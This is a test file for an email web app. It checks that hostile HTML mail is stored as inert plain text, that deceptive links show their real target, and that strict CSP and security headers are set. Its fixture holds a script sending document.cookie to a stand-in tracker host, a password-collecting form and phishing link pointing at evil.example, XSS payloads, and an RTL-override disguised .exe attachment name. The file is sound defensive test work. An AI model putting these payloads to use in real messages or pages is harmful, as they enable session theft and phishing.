import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import { test } from "node:test";
import { eq } from "drizzle-orm";
import { createTestApp } from "../support/app.ts";
import { getMail } from "../../src/core/contracts/mail.ts";
import { listAttachments } from "../../src/core/contracts/attachments.ts";
import { createDb } from "../../src/worker/db/client.ts";
import { mail } from "../../src/worker/db/schema/index.ts";
import { receiveEmail } from "../../src/worker/inbound.ts";

const disguised = "invoice‮fdp.exe";
const hostileHtml = [
  "<html><head><style>body{background:url(https://tracker.example/css.gif)}</style>",
  "<script>fetch('https://tracker.example/js?c='+document.cookie)</script></head>",
  '<body onload="alert(1)"><p>Please <a href="https://evil.example/login">https://bank.example/login</a></p>',
  '<img src="https://tracker.example/pixel.gif?u=owner" width="1" height="1">',
  '<a href="javascript:alert(2)">Open statement</a>',
  '<iframe src="https://evil.example/frame"></iframe>',
  '<form action="https://evil.example/collect"><input name="password"></form>',
  "<svg><script>alert(3)</script></svg>",
  "<p>Total due: 120 EUR</p></body></html>",
].join("\n");
function hostileMime(address: string) {
  return [
    "From: Billing <billing@example.test>",
    `To: ${address}`,
    "Message-ID: <hostile-html@example.test>",
    "Subject: Statement",
    "MIME-Version: 1.0",
    'Content-Type: multipart/mixed; boundary="hostile"',
    "",
    "--hostile",
    "Content-Type: text/html; charset=utf-8",
    "",
    hostileHtml,
    "--hostile",
    "Content-Type: application/octet-stream",
    `Content-Disposition: attachment; filename*=utf-8''${encodeURIComponent(disguised)}`,
    "Content-Transfer-Encoding: base64",
    "",
    "TVo=",
    "--hostile--",
    "",
  ].join("\r\n");
}

test("hostile HTML mail is stored as inert text without remote content, scripts or hidden link targets", async () => {
  const t = await createTestApp();
  try {
    const owner = await t.signUp("hostile-owner@example.test");
    const boxes = (await (await t.request("/api/mailboxes", { cookie: owner.cookie })).json()) as {
      mailboxes: { address: string }[];
    };
    const data = new TextEncoder().encode(hostileMime(boxes.mailboxes[0]!.address));
    let rejected: string | null = null;
    await receiveEmail(
      {
        from: "billing@example.test",
        to: boxes.mailboxes[0]!.address,
        raw: new ReadableStream<Uint8Array>({
          start(controller) {
            controller.enqueue(data);
            controller.close();
          },
        }),
        rawSize: data.byteLength,
        headers: new Headers(),
        setReject(reason: string) {
          rejected = reason;
        },
        forward: async () => ({ messageId: "forward-test" }),
        reply: async () => ({ messageId: "reply-test" }),
      } satisfies ForwardableEmailMessage,
      t.env,
      { waitUntil() {} },
    );
    assert.equal(rejected, null);
    const [row] = await createDb(t.env.DB)
      .select()
      .from(mail)
      .where(eq(mail.messageId, "<hostile-html@example.test>"));
    const response = await t.request(`/api/mail/${row!.id}`, { cookie: owner.cookie });
    assert.match(response.headers.get("content-type") ?? "", /^application\/json/);
    const { message } = getMail.response.parse(await response.json());
    // The reading view is plain text: no markup, script bodies or remote resources survive.
    assert.doesNotMatch(message.text, /[<>]/);
    assert.doesNotMatch(message.text, /tracker\.example|document\.cookie|alert\(1\)|alert\(3\)/);
    // A deceptive link shows its actual target next to its visible text.
    assert.match(message.text, /https:\/\/bank\.example\/login \[https:\/\/evil\.example\/login\]/);
    assert.match(message.text, /Total due: 120 EUR/);
    // The stored name stays exact; clients neutralize reordering controls for display.
    const files = listAttachments.response.parse(
      await (await t.request(`/api/mail/${row!.id}/attachments`, { cookie: owner.cookie })).json(),
    );
    assert.deepEqual(
      files.attachments.map((file) => file.filename),
      [disguised],
    );
  } finally {
    await t.dispose();
  }
});

test("worker responses, including errors, forbid framing, sniffing and referrers", async () => {
  const t = await createTestApp();
  try {
    const owner = await t.signUp("headers-owner@example.test");
    for (const [path, cookie, status] of [
      ["/healthz", undefined, 200],
      ["/api/mailboxes", undefined, 401],
      ["/api/mailboxes", owner.cookie, 200],
      ["/api/does-not-exist", owner.cookie, 404],
    ] as const) {
      const response = await t.request(path, cookie ? { cookie } : {});
      assert.equal(response.status, status, path);
      assert.equal(response.headers.get("x-content-type-options"), "nosniff", path);
      assert.equal(response.headers.get("x-frame-options"), "DENY", path);
      assert.equal(response.headers.get("referrer-policy"), "no-referrer", path);
      assert.match(
        response.headers.get("content-security-policy") ?? "",
        /default-src 'none'.*frame-ancestors 'none'/,
        path,
      );
    }
  } finally {
    await t.dispose();
  }
});

test("static app documents ship a strict CSP without inline script, eval, remote images or framing", async () => {
  const rules = await readFile(new URL("../../public/_headers", import.meta.url), "utf8");
  const policy = rules.match(/^\s+Content-Security-Policy: (.+)$/m)?.[1] ?? "";
  const directives = new Map(
    policy.split(";").map((part) => {
      const [name, ...values] = part.trim().split(/\s+/);
      return [name!, values.join(" ")] as const;
    }),
  );
  assert.equal(directives.get("script-src"), "'self'");
  assert.equal(directives.get("img-src"), "'self'");
  assert.equal(directives.get("connect-src"), "'self'");
  assert.equal(directives.get("object-src"), "'none'");
  assert.equal(directives.get("frame-ancestors"), "'none'");
  assert.doesNotMatch(policy, /unsafe-inline|unsafe-eval|\*|https?:/);
  assert.match(rules, /^\/\*$/m);
  assert.match(rules, /^\s+X-Content-Type-Options: nosniff$/m);
  assert.match(rules, /^\s+Referrer-Policy: no-referrer$/m);
});

test("Turnstile and the isolated signature preview have their own narrow policies", async () => {
  const { HUMAN_CHECK_PAGES } = await import("../../src/web/lib/turnstile.ts");
  const rules = await readFile(new URL("../../public/_headers", import.meta.url), "utf8");
  const blocks = new Map<string, string[]>();
  let current: string[] | null = null;
  for (const line of rules.split("\n")) {
    if (!line.trim() || line.startsWith("#")) continue;
    if (!/^\s/.test(line)) blocks.set(line.trim(), (current = []));
    else current?.push(line.trim());
  }
  const policy = (path: string) =>
    blocks
      .get(path)
      ?.find((line) => line.startsWith("Content-Security-Policy:"))
      ?.slice(25) ?? "";
  const base = policy("/*");
  const challenge = "https://challenges.cloudflare.com";
  const previewPaths = ["/signature-logo-preview", "/signature-logo-preview.html"];
  assert.deepEqual(
    [...blocks.keys()],
    ["/*", ...HUMAN_CHECK_PAGES, "/assets/*", "/sw.js", ...previewPaths],
  );
  assert.deepEqual(blocks.get("/assets/*"), ["Cache-Control: public, max-age=31536000, immutable"]);
  // The notification service worker only changes caching; it keeps the shared policy.
  assert.deepEqual(blocks.get("/sw.js"), ["Cache-Control: no-cache"]);
  for (const path of HUMAN_CHECK_PAGES) {
    // Detach the shared policy: two CSP headers would both apply and block the widget.
    assert.deepEqual(blocks.get(path)?.[0], "! Content-Security-Policy", path);
    assert.equal(
      policy(path),
      base
        .replace("script-src 'self';", `script-src 'self' ${challenge};`)
        .replace("frame-src 'self';", `frame-src 'self' ${challenge};`),
      path,
    );
  }
  for (const path of previewPaths) {
    assert.deepEqual(
      blocks.get(path),
      [
        "! Content-Security-Policy",
        "! X-Frame-Options",
        "Content-Security-Policy: default-src 'none'; script-src 'self'; style-src 'unsafe-inline'; img-src https:; base-uri 'none'; frame-ancestors 'self'; sandbox allow-scripts",
        "X-Frame-Options: SAMEORIGIN",
      ],
      path,
    );
  }
});
